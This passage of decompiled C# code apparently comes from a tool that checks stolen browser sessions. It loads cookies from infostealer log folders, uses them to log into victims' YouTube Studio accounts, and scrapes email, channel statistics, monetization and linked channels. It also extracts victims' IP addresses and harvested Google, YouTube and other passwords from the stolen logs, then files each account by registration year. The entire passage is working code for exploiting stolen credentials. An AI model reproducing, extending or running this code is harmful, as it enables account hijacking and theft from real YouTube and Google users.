												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("SAPISID") && !httpRequest.Cookies.ContainsKey("__Secure-1PAPISID") && !httpRequest.Cookies.ContainsKey("__Secure-3PAPISID") && !cookieDictionary.ContainsKey("SAPISID") && !cookieDictionary.ContainsKey("__Secure-1PAPISID") && !cookieDictionary.ContainsKey("__Secure-3PAPISID"))
						{
							result = "false";
							break;
						}
						httpRequest.AllowAutoRedirect = true;
						httpRequest.AddHeader("Accept", "*/*");
						httpRequest.AddHeader("Upgrade-Insecure-Requests", "1");
						httpRequest.AddHeader("DNT", "1");
						string text3 = httpRequest.Get("https://studio.youtube.com/", null).ToString();
						if (!text3.Contains("\"CHANNEL_ID\":\"") && cookieDictionary.Count > 0)
						{
							httpRequest.Cookies = cookieDictionary;
							text3 = httpRequest.Get("https://studio.youtube.com/", null).ToString();
						}
						if (text3.Contains("\"CHANNEL_ID\":\""))
						{
							string text4 = string.Empty;
							string text5 = string.Empty;
							string text6 = string.Empty;
							if (MainWindow.youtube_i)
							{
								try
								{
									string text7 = Alphaleonis.Win32.Filesystem.Path.GetDirectoryName(link);
									if (Alphaleonis.Win32.Filesystem.File.Exists(text7.Replace("Browsers", "").Replace("_Cookies", "") + "ip.txt"))
									{
										text7 = text7.Replace("Browsers", "").Replace("_Cookies", "") + "ip.txt";
									}
									if (Alphaleonis.Win32.Filesystem.File.Exists(text7.Replace("Browsers", "").Replace("Cookies", "") + "UserInformation.txt"))
									{
										text7 = text7.Replace("Browsers", "").Replace("Cookies", "") + "UserInformation.txt";
									}
									if (Alphaleonis.Win32.Filesystem.File.Exists(text7))
									{
										string[] array4 = Alphaleonis.Win32.Filesystem.File.ReadAllLines(text7);
										if (array4.Length != 0)
										{
											for (int i = 0; i < array4.Length; i++)
											{
												if (array4[i].Contains("IP:"))
												{
													text6 = "\r\nIP: " + array4[i].Replace(" ", "").Replace("IP:", "").Trim();
												}
											}
										}
									}
								}
								catch
								{
								}
							}
							if (MainWindow.youtube_p)
							{
								try
								{
									string text8 = Alphaleonis.Win32.Filesystem.Path.GetDirectoryName(link);
									if (Alphaleonis.Win32.Filesystem.File.Exists(text8.Replace("Browsers", "").Replace("_Cookies", "") + "_AllPasswords_list.txt"))
									{
										text8 = text8.Replace("Browsers", "").Replace("_Cookies", "") + "_AllPasswords_list.txt";
									}
									if (Alphaleonis.Win32.Filesystem.File.Exists(text8.Replace("Browsers", "").Replace("Cookies", "") + "Passwords.txt"))
									{
										text8 = text8.Replace("Browsers", "").Replace("Cookies", "") + "Passwords.txt";
									}
									if (Alphaleonis.Win32.Filesystem.File.Exists(text8))
									{
										List<string> list = new List<string>();
										List<string> list2 = new List<string>();
										List<string> list3 = new List<string>();
										string[] array5 = Alphaleonis.Win32.Filesystem.File.ReadAllLines(text8);
										if (array5.Length != 0)
										{
											for (int j = 0; j < array5.Length; j++)
											{
												array5[j] = array5[j].Replace(" ", "");
												if (array5[j].Contains("USER:") || array5[j].Contains("Login:") || array5[j].Contains("Username:") || array5[j].Contains("User:") || array5[j].Contains("LOGIN:") || array5[j].Contains("USERNAME:"))
												{
													list.Add(array5[j].Replace("USER:", "").Replace("Login:", "").Replace("Username:", "").Replace("User:", "").Replace("LOGIN:", "").Replace("USERNAME:", ""));
												}
												if (array5[j].Contains("PASS:") || array5[j].Contains("Value:") || array5[j].Contains("Password:") || array5[j].Contains("Pass:") || array5[j].Contains("VALUE:") || array5[j].Contains("PASSWORD:"))
												{
													list2.Add(array5[j].Replace("PASS:", "").Replace("Value:", "").Replace("Password:", "").Replace("Pass:", "").Replace("VALUE:", "").Replace("PASSWORD:", ""));
												}
												if (array5[j].Contains("URL:") || array5[j].Contains("Url:") || array5[j].Contains("LINK:") || array5[j].Contains("Link:") || array5[j].Contains("Hostname:") || array5[j].Contains("HOST:"))
												{
													list3.Add(array5[j].Replace("URL:", "").Replace("Url:", "").Replace("LINK:", "").Replace("Link:", "").Replace("Hostname:", "").Replace("HOST:", ""));
												}
											}
											if (list.Count > 0)
											{
												List<string> list4 = new List<string>();
												List<string> list5 = new List<string>();
												for (int k = 0; k < list.Count; k++)
												{
													if (list3[k].Contains(".google.com") || list3[k].Contains("youtube.com"))
													{
														list4.Add(list[k].Replace(" ", "").Replace("|", "").Trim() + ":" + list2[k].Replace(" ", "").Replace("|", "").Trim());
													}
													else
													{
														list5.Add(list[k].Replace(" ", "").Replace("|", "").Trim() + ":" + list2[k].Replace(" ", "").Replace("|", "").Trim());
													}
												}
												HashSet<string> values = new HashSet<string>(list4, StringComparer.OrdinalIgnoreCase);
												text4 = "\r\n-----Passwords Google, YouTube-----\r\n" + string.Join("\r\n", values) + "\r\n\r\n";
												HashSet<string> values2 = new HashSet<string>(list5, StringComparer.OrdinalIgnoreCase);
												text5 = "-----All Passwords-----\r\n" + string.Join("\r\n", values2) + "\r\n\r\n";
											}
										}
									}
								}
								catch
								{
								}
							}
							string text9 = this.resfold + "\\YouTube";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9);
							}
							string channelid = MainWindow.Pars(text3, "\"CHANNEL_ID\":\"", "\"", 0);
							string str = MainWindow.Pars(text3, "\"DATASYNC_ID\":\"", "|", 0);
							string text10 = string.Empty;
							if (text3.Contains("\"subscriberCount\":\""))
							{
								text10 = MainWindow.Pars(text3, "\"subscriberCount\":\"", "\"", 0);
								text10 = text10.Trim();
							}
							else
							{
								text10 = "0";
							}
							string text11 = string.Empty;
							string verified = string.Empty;
							if (text3.Contains("\"isNameVerified\":"))
							{
								verified = MainWindow.Pars(text3, "},\"timeCreatedSeconds\":\"", "\"channelVisibility\":", 0);
								verified = MainWindow.Pars(verified, "\"isNameVerified\":", ",", 0);
							}
							else
							{
								verified = "false";
							}
							if (text3.Contains("\"videoCount\":\""))
							{
								text11 = MainWindow.Pars(text3, "\"videoCount\":\"", "\"", 0);
							}
							else
							{
								text11 = "0";
							}
							string monetize = string.Empty;
							if (text3.Contains("\"isMonetized\":"))
							{
								monetize = MainWindow.Pars(text3, "},\"timeCreatedSeconds\":\"", "\"channelVisibility\":", 0);
								monetize = MainWindow.Pars(monetize, "\"isMonetized\":", ",", 0);
							}
							else
							{
								monetize = "false";
							}
							string text12 = string.Empty;
							if (text3.Contains("\"totalVideoViewCount\":\""))
							{
								text12 = MainWindow.Pars(text3, "\"totalVideoViewCount\":\"", "\"", 0);
							}
							else
							{
								text12 = "0";
							}
							text3 = httpRequest.Get("https://studio.youtube.com/getAccountSwitcherEndpoint", null).ToString();
							string text13 = string.Empty;
							if (text3.Contains("\"email\":{\"simpleText\":\""))
							{
								text13 = MainWindow.Pars(text3, "\"email\":{\"simpleText\":\"", "\"", 0);
							}
							else
							{
								text13 = "Not Found";
							}
							string brand = "false";
							if (text3.Contains("\"datasyncId\":\"" + str + "||\""))
							{
								brand = "false";
							}
							else
							{
								brand = "true";
							}
							int allsub = Convert.ToInt32(text10);
							int allviews = Convert.ToInt32(text12);
							int allvid = Convert.ToInt32(text11);
							string[] channels = text3.Substrings("\"clientCacheKey\":\"", "\"", StringComparison.Ordinal);
							string text14 = string.Empty;
							if (channels.Length != 0)
							{
								httpRequest.ClearAllHeaders();
								httpRequest.Cookies.Clear();
								for (int l = 0; l < channels.Length; l++)
								{
									channels[l] = "UC" + channels[l];
									if (channels[l] != channelid)
									{
										text3 = httpRequest.Get("https://www.googleapis.com/youtube/v3/channels?part=statistics&id=" + channels[l] + "&key=" + this.ytapikey, null).ToString();
										string text15 = string.Empty;
										string text16 = string.Empty;
										string text17 = string.Empty;
										if (text3.Contains("\"subscriberCount\": \""))
										{
											text15 = MainWindow.Pars(text3, "\"subscriberCount\": \"", "\"", 0);
											allsub += Convert.ToInt32(text15);
										}
										else
										{
											text15 = "ErrorCheck";
										}
										if (text3.Contains("\"viewCount\": \""))
										{
											text16 = MainWindow.Pars(text3, "\"viewCount\": \"", "\"", 0);
											allviews += Convert.ToInt32(text16);
										}
										else
										{
											text16 = "ErrorCheck";
										}
										if (text3.Contains("\"videoCount\": \""))
										{
											text17 = MainWindow.Pars(text3, "\"videoCount\": \"", "\"", 0);
											allvid += Convert.ToInt32(text17);
										}
										else
										{
											text17 = "ErrorCheck";
										}
										text3 = httpRequest.Get("https://www.youtube.com/channel/" + channels[l] + "/about", null).ToString();
										string text18 = string.Empty;
										if (text3.Contains("\"joinedDateText\""))
										{
											text18 = MainWindow.Pars(text3, "\"joinedDateText\":{\"runs\":", "]", 0);
											text18 = MainWindow.Pars(text18, "},{\"text\":\"", "\"}", 0);
										}
										else
										{
											text18 = "ErrorCheck";
										}
										text14 = string.Concat(new string[]
										{
											text14,
											"SUBS: ",
											text15,
											" | VIDEOS: ",
											text17,
											" | VIEWS: ",
											text16,
											" | REG: ",
											text18,
											" | CHANNEL: https://www.youtube.com/channel/",
											channels[l],
											"\r\n"
										});
									}
								}
								if (text14 == "")
								{
									text14 = "Channels Not Found.\r\n";
								}
							}
							else
							{
								text14 = "Channels Not Found.\r\n";
							}
							httpRequest.ClearAllHeaders();
							httpRequest.Cookies.Clear();
							text3 = httpRequest.Get("https://www.youtube.com/channel/" + channelid + "/about", null).ToString();
							string joined = string.Empty;
							if (text3.Contains("\"joinedDateText\""))
							{
								joined = MainWindow.Pars(text3, "\"joinedDateText\":{\"runs\":", "]", 0);
								joined = MainWindow.Pars(joined, "},{\"text\":\"", "\"}", 0);
							}
							else
							{
								joined = "ErrorCheck";
							}
							if (this.soft)
							{
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\"))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\");
								}
								if (joined.Contains("2005"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2005"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2005");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2005\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2006"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2006"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2006");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2006\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2007"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2007"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2007");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2007\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2008"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2008"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2008");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2008\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2009"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2009"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2009");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2009\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2010"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2010"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2010");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2010\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2011"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2011"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2011");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2011\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2012"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2012"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2012");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2012\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2013"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2013"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2013");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2013\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2014"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2014"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2014");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2014\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2015"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2015"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2015");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2015\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2016"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2016"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2016");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2016\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2017"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2017"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2017");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2017\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2018"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2018"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2018");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2018\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
										monetize,
										"] [brand ",
										brand,
										"] [",
										channels.Length.ToString(),
										" channels] [",
										joined,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nAll Channels: ",
										channels.Length.ToString(),
										text6,
										"\r\n-----Main Channel-----\r\nSubscribers: ",
										text10,
										"\r\nVideos: ",
										text11,
										"\r\nViews: ",
										text12,
										"\r\nMonetized: ",
										monetize,
										"\r\nBrand: ",
										brand,
										"\r\nVerified: ",
										verified,
										"\r\nRegistered: ",
										joined,
										"\r\nEmail: ",
										text13,
										"\r\nChannel: https://www.youtube.com/channel/",
										channelid,
										"\r\n-----Other Channels-----\r\n",
										text14,
										text4,
										text5,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								if (joined.Contains("2019"))
								{
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2019"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text9 + "\\Sorted by Year\\2019");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text9,
										"\\Sorted by Year\\2019\\[",
										allsub.ToString(),
										" sub] [",
										allvid.ToString(),
										" videos] [",
										allviews.ToString(),
										" views] [monetize ",
